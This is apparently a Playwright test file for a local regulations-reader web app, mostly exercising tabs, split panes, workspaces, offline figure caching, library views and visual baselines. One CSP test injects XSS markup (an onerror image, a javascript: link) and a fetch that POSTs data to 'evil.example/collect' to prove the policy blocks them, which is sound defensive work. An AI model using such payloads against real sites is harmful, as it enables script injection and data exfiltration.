        page.locator(".reg-body a.xref[href*='1910.134']").first.click()
        page.wait_for_selector("#cite-pop [data-peek-split]", timeout=5000)
        page.locator("#cite-pop [data-peek-split]").click()
        page.wait_for_selector(".main-stage.is-split #split-pane .reg-body", timeout=5000)
        self.assertIn("1910.134", page.inner_text("#split-pane .split-head-title"))
        self.assertEqual(page.locator("#split-tabs .reader-tab").count(), 1)

        # Pin & Cited-by from secondary reader (offering in-app Tab + Split).
        page.locator("#split-btn-pin").click()
        page.wait_for_selector("#pin-pop:not([hidden]) .pin-new input", timeout=5000)
        page.fill("#pin-pop .pin-new input", "Split Pin Workspace")
        page.press("#pin-pop .pin-new input", "Enter")
        self.assertIn("Pinned", page.inner_text("#split-btn-pin"))
        page.keyboard.press("Escape")

        page.locator("#split-btn-cited").click()
        page.wait_for_selector("#cite-pop .cited-row", timeout=5000)
        self.assertEqual(page.locator("#cite-pop [data-cited-tab]").count(), 1)
        page.keyboard.press("Escape")

        # Wide (52%) toggle and hover .para-tools on secondary reader.
        page.locator("[data-split-act='wide']").click()
        self.assertTrue(page.evaluate(
            "document.querySelector('.main-stage').classList.contains('is-split-wide')"
        ))
        # The Wide toggle animates grid-template-columns; hovering mid-animation can land the
        # pointer on a paragraph that is still moving, so wait for the layout to settle.
        page.wait_for_function(
            "() => document.querySelector('.main-stage').getAnimations({subtree: true}).every(a => a.playState !== 'running')",
            timeout=5000,
        )
        split_para = page.locator("#split-pane .split-body .reg-p[id]").first
        split_para.hover()
        self.assertEqual(split_para.locator(".para-tools").count(), 1)

        # 3. Going a second & third step out: open 40 CFR 261.3 as Split Tab 2,
        #    then from inside 261.3 click "40 CFR part 262" -> Open side-by-side tab -> Split Tab 3!
        page.locator(".reg-body a.xref[href*='/title/40/section/261.3']").first.click()
        page.wait_for_selector("#cite-pop [data-peek-split]", timeout=5000)
        page.locator("#cite-pop [data-peek-split]").click()
        page.wait_for_selector("#split-pane .split-head-title:has-text('261.3')", timeout=5000)
        self.assertEqual(page.locator("#split-tabs .reader-tab").count(), 2)

        page.locator("#split-pane .reg-body a.xref[href*='/title/40/part/262']").first.click()
        page.wait_for_selector("#cite-pop [data-peek-split]", timeout=5000)
        self.assertEqual(page.locator("#cite-pop [data-peek-tab]").count(), 1)
        self.assertEqual(page.locator("#cite-pop [data-peek-replace-split]").count(), 1)
        page.locator("#cite-pop [data-peek-split]").click()
        page.wait_for_selector("#split-pane .split-head-title:has-text('Part 262')", timeout=5000)
        self.assertEqual(page.locator("#split-tabs .reader-tab").count(), 3)

        # 4. Save the entire main + side-by-side research tab group to a Workspace, close split,
        #    and restore it from the Workspace detail page.
        page.locator("[data-split-tabs-act='save-group']").click()
        page.wait_for_selector("#pin-pop:not([hidden]) #pin-group-name", timeout=5000)
        page.fill("#pin-pop #pin-group-name", "HAZMAT + RCRA Multi-Step")
        page.fill("#pin-pop .pin-new input", "Research Path Workspace")
        page.press("#pin-pop .pin-new input", "Enter")

        # Close split pane cleanly before restoring from Workspace.
        page.locator("[data-split-act='close']").click()
        self.assertTrue(page.locator("#split-pane").is_hidden())

        page.goto(f"{ENV.base_url}/#/projects")
        page.wait_for_selector(".proj-card a:has-text('Research Path Workspace')", timeout=5000)
        self.assertIn("tab group", page.inner_text(".proj-card:has-text('Research Path Workspace')"))
        page.locator(".proj-card a:has-text('Research Path Workspace')").click()
        page.wait_for_selector(".proj-tabgroup", timeout=5000)
        self.assertIn("HAZMAT + RCRA Multi-Step", page.inner_text(".proj-tabgroup-name"))
        page.locator("[data-proj-act='tabgroup-restore']").first.click()

        page.wait_for_selector("#main-tabs:not([hidden]) .reader-tab", timeout=5000)
        page.wait_for_selector(".main-stage.is-split #split-tabs .reader-tab", timeout=5000)
        self.assertEqual(page.locator("#main-tabs .reader-tab").count(), 2)
        self.assertEqual(page.locator("#split-tabs .reader-tab").count(), 3)

        # Switch split back to 261.3, swap with main, open Full Part in split cleanly.
        page.locator("#split-tabs [data-split-tab]", has_text="261.3").click()
        page.wait_for_selector("#split-pane .split-head-title:has-text('261.3')", timeout=5000)
        page.locator("#split-pane .split-kicker-link").click()
        page.wait_for_selector("#split-pane [data-split-part][data-split-full='1']", timeout=5000)
        page.locator("#split-pane [data-split-part][data-split-full='1']").click()
        page.wait_for_selector("#split-pane .full-section", timeout=5000)
        self.assertGreaterEqual(page.locator("#split-pane .full-section").count(), 1)

        # 5. Motion setting ("No" / "Less" / "Full") persists to html[data-motion] & localStorage.
        page.goto(f"{ENV.base_url}/#/settings")
        page.wait_for_selector("[data-set='motion'][data-value='less']", timeout=5000)
        page.locator("[data-set='motion'][data-value='less']").click()
        self.assertEqual(page.evaluate("document.documentElement.dataset.motion"), "less")
        self.assertEqual(page.evaluate("localStorage.getItem('motionLevel')"), "less")
        page.locator("[data-set='motion'][data-value='none']").click()
        self.assertEqual(page.evaluate("document.documentElement.dataset.motion"), "none")
        page.locator("[data-set='motion'][data-value='full']").click()
        self.assertEqual(page.evaluate("document.documentElement.dataset.motion"), "full")

        self.assert_no_external_requests()

    def test_reader_new_tab_and_empty_state(self):
        page = self.open_page("/title/29/section/1910.120", "#main-tabs:not([hidden])")
        self.assertEqual(page.locator("#main-tabs .reader-tab").count(), 1)
        self.assertEqual(page.locator("#main-tabs [data-tabs-act='new-tab']").count(), 1)
        self.assertEqual(page.locator("#main-tabs [data-tabs-act='open-split-new']").count(), 1)

        # Open a new empty tab on the main reader.
        page.locator("#main-tabs [data-tabs-act='new-tab']").click()
        page.wait_for_selector(".nt-desk #nt-main-input", timeout=5000)
        self.assertIn("#/tab/new", page.url)
        self.assertEqual(page.locator("#main-tabs .reader-tab").count(), 2)
        self.assertIn("New tab", page.locator("#main-tabs .reader-tab.is-active").inner_text())
        self.assertIn("1910.120", page.locator(".nt-desk").inner_text())

        # Clicking a provision inside the empty tab replaces "New tab" in place (deduping with Tab 1).
        page.locator(".nt-desk [data-nt-href*='1910.120']").first.click()
        page.wait_for_function("() => location.hash.includes('/title/29/section/1910.120')", timeout=5000)
        page.wait_for_function("() => document.querySelectorAll('#main-tabs .reader-tab').length === 1", timeout=5000)
        self.assertEqual(page.locator("#main-tabs .reader-tab").count(), 1)

        # Open side-by-side reader directly to its empty-state new tab.
        page.locator("#main-tabs [data-tabs-act='open-split-new']").click()
        page.wait_for_selector("#split-pane:not([hidden]) .nt-desk.is-split #nt-split-input", timeout=5000)
        self.assertEqual(page.locator("#split-tabs .reader-tab").count(), 1)
        self.assertIn("New tab", page.locator("#split-tabs .reader-tab.is-active").inner_text())

        # Add a second empty split tab via the + button on #split-tabs.
        page.locator("#split-tabs [data-split-tabs-act='new-tab']").click()
        self.assertEqual(page.locator("#split-tabs .reader-tab").count(), 2)

        # Pick a recent provision inside the active empty split tab; replaces it in place.
        page.locator("#split-pane .nt-desk [data-nt-href*='1910.120']").first.click()
        page.wait_for_selector("#split-pane .split-head-title:has-text('1910.120')", timeout=5000)
        self.assertEqual(page.locator("#split-tabs .reader-tab").count(), 2)
        self.assert_no_external_requests()

    def test_help_settings_drawer_and_env_modal_behavior(self):
        # 1. Clicking Settings in the primary sidebar navigates directly to #/settings (closing the framework drawer).
        page = self.open_page("/section/1910.135", "#activity-rail")
        page.click('#activity-rail a[data-target="settings"]')
        page.wait_for_selector('#view [data-set], #view [data-open-env]', timeout=5000)
        self.assertTrue(page.evaluate("document.documentElement.classList.contains('drawer-retracted')"))
        set_text = page.inner_text('#view').lower()
        for section in ("appearance", "claude", "news", "storage", "keyboard"):
            self.assertIn(section, set_text)

        # 2. #/help renders outcome-framed cards, RSS links, and collapsible .env footnote.
        page.goto(f"{ENV.base_url}/#/help")
        page.wait_for_selector('.help-card .help-logo', timeout=5000)
        help_text = page.inner_text('#view')
        self.assertIn("Connections & keys", help_text)
        self.assertIn("What is a .env file?", help_text)
        self.assertEqual(page.locator(".help-card.is-left, .help-card.is-right").count(), 0)
        page.click('[data-open-env="dol_api_key"]')
        page.wait_for_selector('#env-modal:not([hidden])', timeout=5000)
        page.keyboard.press("Escape")
        page.wait_for_selector('#env-modal[hidden]', timeout=5000, state="attached")
        self.assert_no_external_requests()

    def test_offline_reading_figures_cache_marks_and_preamble_marks(self):
        """Network-blocked after installation: remote figures are clearly marked as not cached,
        a cached preamble reads fully offline, and an uncached preamble is marked as such with
        an official-source link rather than a generic failure."""
        # A cached FR body (the second open would be offline) is seeded directly.
        doc_cached = FR_DOC_RULE["document_number"]
        with closing(news_store.connect()) as con:
            news_store.save_fr_body(con, doc_cached, "<p>Offline cached preamble body.</p>", FROZEN)
            con.commit()
        page = self.open_page(f"/news/fr/{doc_cached}", ".fr-doc-body")
        self.assertIn("Offline cached preamble body.", page.inner_text(".fr-doc-body"))
        self.assertIn("Cached copy", page.inner_text(".fr-cache-note"))
        self.assert_no_external_requests()
        page.close()

        # An uncached preamble with metadata already synced: the server reports it as not cached.
        doc_uncached = FR_DOC_NOTICE["document_number"]
        with mock.patch.object(news_api.news, "fetch_fr_body",
                               side_effect=news_api.news.SourceUnavailable("offline")):
            page = self.open_page(f"/news/fr/{doc_uncached}", ".fr-doc-page")
            self.assertIn("Preamble not cached offline", page.inner_text(".fr-doc-page"))
            self.assertIn("FederalRegister.gov", page.inner_text(".fr-doc-page"))
            self.assert_no_external_requests()
            page.close()

        # A remote figure in a full section degrades to an eCFR link with a visible "not cached"
        # note; the only external request attempted is the image host (blocked by this suite).
        page = self.open_page("/section/1910.1200/full", ".reg-figure")
        self.assertIn("not cached offline", page.inner_text(".reg-figure-note").lower())
        fig = page.locator(".reg-figure").first
        fig.scroll_into_view_if_needed()
        page.wait_for_selector(".reg-figure:not(:has(img))", timeout=10000, state="attached")
        self.assertIn("not cached offline", page.inner_text(".reg-figure").lower())
        self.assertTrue(all(u.startswith("https://img.federalregister.gov/") for u in self.external), self.external)
        page.close()

        # Once cached locally in figures.sqlite3 with sideways rotation metadata, it renders
        # completely offline with zero "not cached offline" note and rotates upright (landscape).
        import struct
        import zlib
        from app import figures, store

        w, h = 160, 320
        rows = bytearray()
        for y in range(h):
            rows.append(0)
            for x in range(w):
                ink = (x % 24) < 10 and (x % 3) == 0 and (y % 10) < 7
                rows.append(20 if ink else 255)
                rows.append(255)

        def _chunk(ctype: bytes, payload: bytes) -> bytes:
            return struct.pack(">I", len(payload)) + ctype + payload + struct.pack(">I", zlib.crc32(ctype + payload) & 0xFFFFFFFF)

        sideways_png = (
            b"\x89PNG\r\n\x1a\n"
            + _chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 4, 0, 0, 0))
            + _chunk(b"IDAT", zlib.compress(bytes(rows)))
            + _chunk(b"IEND", b"")
        )
        self.external.clear()
        figures.put_figure("ER08JA26.000", sideways_png, "https://img.federalregister.gov/ER08JA26.000/ER08JA26.000_original_size.png")
        store.clear_caches()
        try:
            page = self.open_page("/section/1910.1200/full", ".reg-figure.is-cached img")
            self.assertEqual(page.locator(".reg-figure-note").count(), 0)
            self.assertEqual(page.locator(".cfr-appendix-banner").count(), 1)
            fig_cached = page.locator(".reg-figure.is-cached").first
            fig_cached.scroll_into_view_if_needed()
            page.wait_for_function(
                "() => { const im = document.querySelector('.reg-figure.is-cached img'); return im && im.complete && im.naturalWidth > im.naturalHeight; }",
                timeout=10000,
            )
            dims = page.evaluate(
                "() => { const im = document.querySelector('.reg-figure.is-cached img'); return [im.naturalWidth, im.naturalHeight]; }"
            )
            self.assertEqual(dims, [320, 160])
            self.assert_no_external_requests()
            page.close()
        finally:
            figures.db_path().unlink(missing_ok=True)
            store.clear_caches()

    def test_search_coverage_and_resolver_in_search_bar(self):
        page = self.open_page("/search?q=hazard&scope=all", ".search-page")
        page.wait_for_selector(".search-coverage .search-coverage-scope", timeout=10000)
        cov_text = page.inner_text(".search-coverage")
        self.assertIn("Searched:", cov_text)
        self.assertIn("CFR Title", cov_text)
        self.assertIn("eCFR", cov_text)
        self.assertGreaterEqual(page.locator(".search-coverage-sources a").count(), 1)
        self.assert_no_external_requests()
        # Typing a citation resolves it in the dropdown and Enter opens it in the reader.
        page.fill("#search", "29 CFR 1910.1200")
        page.wait_for_selector("#search-dropdown .sd-resolved", timeout=10000)
        self.assertIn("1910.1200", page.inner_text("#search-dropdown .sd-resolved"))
        page.press("#search", "Enter")
        page.wait_for_function("() => location.hash.startsWith('#/title/29/section/1910.1200')", timeout=10000)
        self.assert_no_external_requests()
        page.close()

    def test_newsroom_filters_setup_notice_and_activity_popover(self):
        import json as _json
        page = self.open_page("/news", "#news-q")
        # 7 tabs rendered (the last, Unified Agenda, has its own view)
        self.assertEqual(page.locator('.news-tabs [role="tab"]').count(), 7)
        # Filter input debounces into hash query
        page.fill('#news-q', 'helmet')
        page.wait_for_function("() => location.hash.includes('q=helmet')", timeout=5000)
        page.fill('#news-q', '')
        page.wait_for_function("() => !location.hash.includes('q=')", timeout=5000)
        # Empty Enforcement state without DOL key links to #/help and opens #env-modal
        page.route("**/api/news?category=enforcement*", lambda route: route.fulfill(
            status=200, content_type="application/json", body=_json.dumps({"articles": [], "total": 0, "offset": 0})))
        page.click('.news-tabs [data-news-cat="enforcement"]')
        page.wait_for_selector('.news-setup [data-open-env="dol_api_key"]', timeout=5000)
        self.assertEqual(page.locator('.news-setup a[href="#/help"]').count(), 1)
        # Activity button on § 1910.134 opens #news-pop with seeded activity and "See all in News" link
        page.goto(f"{ENV.base_url}/#/title/29/section/1910.134")
        page.wait_for_selector('#btn-news-activity:not([hidden])', timeout=10000)
        self.assertIn("rules & citations", (page.locator('#btn-news-activity').get_attribute('aria-label') or page.inner_text('#btn-news-activity')).lower())
        page.click('#btn-news-activity')
        page.wait_for_selector('#news-pop:not([hidden])', timeout=5000)
        pop_text = page.inner_text('#news-pop').lower()
        self.assertIn("federal register & osha activity", pop_text)
        self.assertIn("see all in news", pop_text)
        self.assert_no_external_requests()

    def test_library_front_filter_sort_and_two_click_remove_arming(self):
        page = self.open_page("/library/cfr", ".lib-front .lib-story")
        # Sort toggle
        page.click('.lib-seg [data-sort="number"]')
        self.assertEqual(page.locator('.lib-seg [data-sort="number"]').get_attribute("aria-pressed"), "true")
        # Live filter
        page.fill('#lib-filter', 'zzznomatch')
        page.wait_for_selector('#lib-none:not([hidden])', timeout=5000)
        page.fill('#lib-filter', 'Labor')
        self.assertGreaterEqual(page.locator('.lib-story:not([hidden])').count(), 1)
        # Hover the story card so actions reveal, then first click on Remove arms the button + announces via #nav-live
        story = page.locator('.lib-story:not([hidden])').first
        story.hover()
        rm_btn = story.locator('button[data-act="remove"]')
        rm_btn.click()
        self.assertIn("Confirm remove", rm_btn.inner_text())
        self.assertIn("Press again", page.inner_text('#nav-live'))
        self.assert_no_external_requests()

    def test_library_tabs_usc_catalog_and_legacy_links(self):
        page = self.open_page("/library", "#lib-tabs")
        # Overview is the default tab: five tabs (Overview, Constitution, U.S. Code, Public Laws, CFR), installed shelf and bundles with statutes.
        self.assertEqual(page.locator("#lib-tabs [data-lib-tab]").count(), 5)
        self.assertEqual(page.get_attribute("#lib-tab-overview", "aria-selected"), "true")
        self.assertEqual(page.locator(".lib-corpus-row").count(), 4)
        self.assertEqual(page.locator(".lib-corpus-row .lib-fw-info").count(), 4)
        self.assertEqual(page.locator("#lib-col-const .lib-fw-info").get_attribute("href"), "#/constitution/")
        self.assertEqual(page.locator("#lib-col-usc .lib-fw-info").get_attribute("href"), "#/usc/")
        self.assertEqual(page.locator("#lib-col-plaw .lib-fw-info").get_attribute("href"), "#/law/")
        self.assertEqual(page.locator("#lib-col-cfr .lib-fw-info").get_attribute("href"), "#/cfr/")
        self.assertIn("Federal Register", page.inner_text(".pg-head-acts"))
        # Each framework Info landing route renders cleanly.
        for landing_hash, landing_id in [("#/usc/", "#usc-landing"), ("#/law/", "#plaw-landing"), ("#/cfr/", "#cfr-landing")]:
            page.goto(f"{ENV.base_url}/{landing_hash}")
            page.wait_for_selector(f"{landing_id}.fw-landing", timeout=10000)
            self.assertEqual(page.locator(f"{landing_id} .fw-brief-col").count(), 3)
        page.goto(f"{ENV.base_url}/#/library")
        page.wait_for_selector("#lib-tabs", timeout=10000)
        # The U.S. Code tab lists every title (53 live + 1 reserved) under topic desks, then the
        # appendix titles (5a, 11a, 18a, 28a live; 50a eliminated, under Reserved).
        page.click("#lib-tab-usc")
        page.wait_for_selector(".lib-front[data-lib-tab='usc'] .lib-story[data-ref-tier='usc']", timeout=10000)
        self.assertTrue(page.evaluate("location.hash").startswith("#/library/usc"))
        self.assertEqual(page.locator(".lib-story[data-ref-tier='usc']").count(), 59)
        self.assertEqual(page.locator(".lib-desk[aria-label='Appendices'] .lib-story").count(), 4)
        page.fill("#lib-filter", "29 cfr")
        self.assertEqual(page.locator(".lib-story:not([hidden])").count(), 1)
        # ArrowRight moves to the Public Laws tab, End to CFR, and focus stays on the tablist.
        page.locator("#lib-tab-usc").focus()
        page.keyboard.press("ArrowRight")
        page.wait_for_selector(".lib-front[data-lib-tab='plaw']", timeout=10000)
        self.assertEqual(page.evaluate("document.activeElement.id"), "lib-tab-plaw")
        page.keyboard.press("End")
        page.wait_for_selector(".lib-front[data-lib-tab='cfr'] .lib-seg", timeout=10000)
        self.assertEqual(page.evaluate("document.activeElement.id"), "lib-tab-cfr")
        # A title page for an uninstalled U.S. Code title offers the download and its CFR titles.
        page.goto(f"{ENV.base_url}/#/library/usc/29")
        page.wait_for_selector(".lib-usc-title [data-act='usc-download']", timeout=10000)
        self.assertIn("29 CFR", page.inner_text(".lib-links-band"))
        # Old CFR Library links are rewritten to #/library/cfr/{n}.
        page.goto(f"{ENV.base_url}/#/library/29")
        page.wait_for_selector(".lib-row", timeout=10000)
        self.assertEqual(page.evaluate("location.hash"), "#/library/cfr/29")
        self.assert_no_external_requests()


class ContentSecurityPolicyTests(BrowserCase):
    """SEC-003: the policy app/security.py sends is enforced by the browser, and the app's own
    screens never trip it."""

    RECORD = """
      window.__csp = [];
      document.addEventListener('securitypolicyviolation', e =>
        window.__csp.push(e.effectiveDirective + ' ' + e.blockedURI));
    """
    SCREENS = (                                   # (route, ready selector)
        ("/", ".hm-hero"),                                             # Home
        ("/section/1910.1200", "#view-head"),                          # a section, clause by clause
        ("/section/1910.1200/full", ".reg-figure"),                    # the same section in full, with its figure
        ("/library", "#lib-tabs"),
        ("/calendar", ".cal-front"),
        ("/news", "#news-q"),
        ("/search?q=hazard&scope=all", ".search-view-toggle button"),
        ("/settings", "[data-open-env]"),
        ("/chat", ".ch-shell"),                                   # chat-first home (local opt-in route)
        ("/feed", ".fd-shell"),                                   # follows feed (local opt-in route, empty without follows)
    )

    def setUp(self):
        super().setUp()
        self.context.add_init_script(self.RECORD)

    def test_the_main_screens_stay_inside_the_policy(self):
        from app import security
        for route, ready in self.SCREENS:
            with self.subTest(route=route):
                page = self.context.new_page()
                page.clock.set_fixed_time(FROZEN)
                response = page.goto(f"{ENV.base_url}/#{route}")
                headers = response.headers
                self.assertEqual(headers["content-security-policy"], security.content_security_policy())
                self.assertEqual(headers["x-content-type-options"], "nosniff")
                self.assertEqual(headers["x-frame-options"], "DENY")
                self.assertEqual(headers["referrer-policy"], "same-origin")
                page.wait_for_selector(ready, timeout=15000, state="attached")
                if ready == ".reg-figure":
                    # The figure loads lazily; once its request fails (this suite aborts it) the
                    # reader swaps the image for a link to eCFR.
                    page.locator(ready).first.scroll_into_view_if_needed()
                    page.wait_for_selector(".reg-figure:not(:has(img))", timeout=15000, state="attached")
                page.wait_for_load_state("networkidle")
                self.assertEqual(page.evaluate("window.__csp"), [])
                # The inline pre-paint script ran (allowed by its hash): it sets these two.
                self.assertTrue(page.evaluate("document.documentElement.dataset.motion"))
                self.assertEqual(
                    page.evaluate("document.documentElement.style.getPropertyValue('--reader-size')"), "16px")
                page.close()
        self.assertEqual(self.policy_violations, [])
        # The one outside host the policy allows is the figure host; the request left the page
        # (and was stopped by this suite's router, like every non-local request).
        self.assertTrue(self.external and all(u.startswith("https://img.federalregister.gov/") for u in self.external),
                        self.external)

    def test_injected_markup_cannot_run_or_phone_home(self):
        """What the policy is for: if escaping ever fails and hostile markup reaches innerHTML,
        its handler does not run and nothing is loaded from, or sent to, another host."""
        page = self.open_page("/settings", "[data-open-env]")
        blocked = page.evaluate("""async () => {
          const box = document.createElement('div');
          box.innerHTML = '<img src="https://evil.example/x.png" onerror="window.__ran = 1">'
            + '<img src="/static/missing.png" onerror="window.__ran = 2">'
            + '<a id="js-link" href="javascript:window.__ran = 3">x</a>';
          document.body.appendChild(box);
          const s = document.createElement('script');
          s.textContent = 'window.__ran = 4';
          document.body.appendChild(s);
          document.getElementById('js-link').click();
          let sent = 'sent';
          try { await fetch('https://evil.example/collect', {method: 'POST', body: 'notes'}); } catch (e) { sent = 'refused'; }
          await new Promise(r => setTimeout(r, 300));
          return {ran: window.__ran === undefined ? null : window.__ran, sent, seen: window.__csp};
        }""")
        self.assertIsNone(blocked["ran"])
        self.assertEqual(blocked["sent"], "refused")
        directives = {v.split(" ")[0] for v in blocked["seen"]}
        self.assertLessEqual({"img-src", "script-src-attr", "script-src-elem", "connect-src"}, directives, blocked["seen"])
        self.assertEqual(self.external, [], "a refused request still left the browser")
        self.assertTrue(self.policy_violations)      # the watcher saw them too ...
        self.policy_violations.clear()               # ... and these were the point of the test


@unittest.skipUnless(HAVE_PLAYWRIGHT and HAVE_PIL, "playwright and Pillow are required")
class AccessTokenTests(unittest.TestCase):
    """SEC-002: a browser that reaches the server under a listed, non-loopback name signs in
    with the access token through its own sign-in prompt (HTTP Basic); the single-page app and
    its fetch calls then work unchanged. The name resolves to this machine inside Chromium only."""

    NAME = "reader.test"

    def setUp(self):
        super().setUp()
        import logging
        from app import security
        os.environ["SERVER_ALLOWED_HOSTS"] = self.NAME
        self.addCleanup(os.environ.pop, "SERVER_ALLOWED_HOSTS", None)
        self.token = security.access_token()                       # in the fake titles' temp DATA_DIR
        self.addCleanup(security.token_path().unlink, True)
        self.base = f"http://{self.NAME}:{ENV.port}"
        self.browser = ENV.playwright.chromium.launch(
            args=["--hide-scrollbars", f"--host-resolver-rules=MAP {self.NAME} 127.0.0.1"])
        self.addCleanup(self.browser.close)

        # The server's own access log, switched on for this test, to prove the token never reaches it.
        self.access_lines: list[str] = []
        capture = logging.Handler()
        capture.emit = lambda record: self.access_lines.append(record.getMessage())
        access = logging.getLogger("uvicorn.access")
        level = access.level
        access.addHandler(capture)
        access.setLevel(logging.INFO)
        self.addCleanup(access.setLevel, level)
        self.addCleanup(access.removeHandler, capture)

    def context(self, password: str | None):
        ctx = self.browser.new_context(
            viewport=DESKTOP, reduced_motion="reduce",
            http_credentials={"username": "reader", "password": password} if password is not None else None)
        self.addCleanup(ctx.close)
        ctx.route("**/*", lambda route: route.continue_()
                  if route.request.url.startswith((self.base, "data:")) else route.abort())
        watch_policy_violations(self, ctx)
        return ctx

    def test_a_browser_on_another_computer_signs_in_with_the_token(self):
        # No token, or a wrong one: nothing is served, not even the page or its script.
        for password in (None, "not-the-token"):
            page = self.context(password).new_page()
            self.assertEqual(page.goto(f"{self.base}/").status, 401, password)
            self.assertIn("Access token required", page.inner_text("body"))
            self.assertEqual(page.locator("#view").count(), 0)
            self.assertEqual(page.evaluate("fetch('/api/titles').then(r => r.status)"), 401)

        # The token as the password: the app loads and its own fetch calls carry it by themselves.
        page = self.context(self.token).new_page()
        self.assertEqual(page.goto(f"{self.base}/#/").status, 200)
        page.wait_for_selector(".hm-hero", timeout=15000)
        page.wait_for_selector(".hm-news[data-news-loaded='1']", timeout=15000)
        self.assertEqual(page.inner_text("#hm-sys-cfr .hm-sys-note").strip(), "3")
        self.assertEqual(page.evaluate("fetch('/api/titles').then(r => r.json()).then(t => t.length)"), 3)
        # A state-changing call from the app's own page passes the origin rule and the token rule.
        self.assertEqual(page.evaluate("fetch('/api/library/jobs/clear', {method: 'POST'}).then(r => r.status)"), 200)
        page.goto(f"{self.base}/#/section/1910.135")
        page.wait_for_selector("#btn-pin", timeout=15000)
        self.assertNotIn(self.token, page.url)

        # This computer, meanwhile, is still never asked.
        local = ENV.browser.new_context()
        self.addCleanup(local.close)
        self.assertEqual(local.new_page().goto(f"{ENV.base_url}/").status, 200)

        said = "\n".join(self.access_lines)
        self.assertIn("401", said)
        self.assertIn("/api/titles", said)
        self.assertNotIn(self.token, said)


class ScreenshotCase(BrowserCase):
    def assert_baseline(self, page, name: str):
        page.wait_for_timeout(250)  # let fonts/layout fully settle
        shot = page.screenshot(animations="disabled")
        platform_dir = BASELINE_ROOT / PLATFORM
        path = platform_dir / f"{name}.png"
        if UPDATE_BASELINES:
            platform_dir.mkdir(parents=True, exist_ok=True)
            path.write_bytes(shot)
            return
        if not path.exists():
            self.fail(f"Missing visual baseline {path}; record with UPDATE_BASELINES=1")
        actual = Image.open(io.BytesIO(shot)).convert("RGB")
        expected = Image.open(path).convert("RGB")
        if actual.size != expected.size:
            self.fail(f"{name}: size {actual.size} != baseline {expected.size}")
        mask = ImageChops.difference(actual, expected).convert("L").point(
            lambda v: 255 if v > PIXEL_DELTA else 0)
        bad = sum(1 for px in mask.get_flattened_data() if px)
        frac = bad / (actual.size[0] * actual.size[1])
        if frac > MAX_DIFF_FRACTION:
            debug = platform_dir / f"{name}.actual.png"
            debug.write_bytes(shot)
            self.fail(f"{name}: {frac:.4%} of pixels differ (> {MAX_DIFF_FRACTION:.2%}); "
                      f"actual saved to {debug}")


class DarkDesktopScreens(ScreenshotCase):
    def test_overview(self):
        page = self.open_page("/", ".hm-hero")
        page.wait_for_selector(".hm-news[data-news-loaded='1']", timeout=15000)
        self.assert_baseline(page, "overview-dark-desktop")
        self.assert_no_external_requests()

    def test_section_units(self):
        page = self.open_page("/section/1910.1200", "#view-head")
        self.assert_baseline(page, "section-units-dark-desktop")
        self.assert_no_external_requests()

    def test_news(self):
        page = self.open_page("/news", "#news-q")
        self.assert_baseline(page, "news-dark-desktop")
        self.assert_no_external_requests()

    def test_library(self):
        page = self.open_page("/library", "#view")
        page.wait_for_selector(".lib-front, .lib-story, .lib-metrics", timeout=15000)
        self.assert_baseline(page, "library-dark-desktop")
        self.assert_no_external_requests()

    def test_calendar(self):
        page = self.open_page("/calendar", ".cal-front")
        page.wait_for_selector(".cal-grid td[data-day]", timeout=15000)
        self.assert_baseline(page, "calendar-dark-desktop")
        self.assert_no_external_requests()

    def test_calendar_radar(self):
        page = self.open_page("/calendar?view=radar", ".cal-front")
        page.wait_for_selector(".cal-radar-list", timeout=15000)
        self.assert_baseline(page, "calendar-radar-dark-desktop")
        self.assert_no_external_requests()


class MobileScreens(ScreenshotCase):
    viewport = MOBILE

    def test_section_units_mobile(self):
        page = self.open_page("/section/1910.1200", "#view-head")
        self.assert_baseline(page, "section-units-dark-mobile")
        self.assert_no_external_requests()


if __name__ == "__main__":
    unittest.main()
